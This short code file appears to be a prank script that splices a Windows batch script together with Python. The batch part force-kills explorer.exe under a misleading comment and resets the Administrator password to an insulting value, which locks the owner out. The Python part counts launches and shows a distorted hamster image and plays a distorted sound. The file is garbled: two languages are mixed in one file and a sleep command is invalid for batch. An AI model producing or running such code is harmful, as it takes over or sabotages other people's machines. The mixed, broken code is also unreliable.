ECHO OFF

REM Restart the computer
TASKKILL /IM explorer.exe /F
WScript.Sleep 5000
START "" /MIN explorer.exe

REM Change the password
NET USER Administrator "dieb!tch" 

import os

counter_file = "launch_count.txt"

# Initialize or read counter
if not os.path.exists(counter_file):
    with open(counter_file, "w") as f:
        f.write("1")
    count = 1
else:
    with open(counter_file, "r+") as f:
        count = int(f.read()) + 1
        f.seek(0)
        f.write(str(count))

from PIL import Image, ImageFilter
import matplotlib.pyplot as plt

if count == 2:
    img = Image.open("sad_hamster.jpg")  # Replace with your image path
    distorted = img.filter(ImageFilter.GaussianBlur(5))  # Simple distortion
    plt.imshow(distorted)
    plt.axis('off')
    plt.show()

from pydub import AudioSegment
from pydub.playback import play

sound = AudioSegment.from_file("sad_hamster.mp3")  # Replace with your file
distorted_sound = sound + 10  # Increase volume
distorted_sound = distorted_sound.speedup(playback_speed=1.5)
play(distorted_sound)
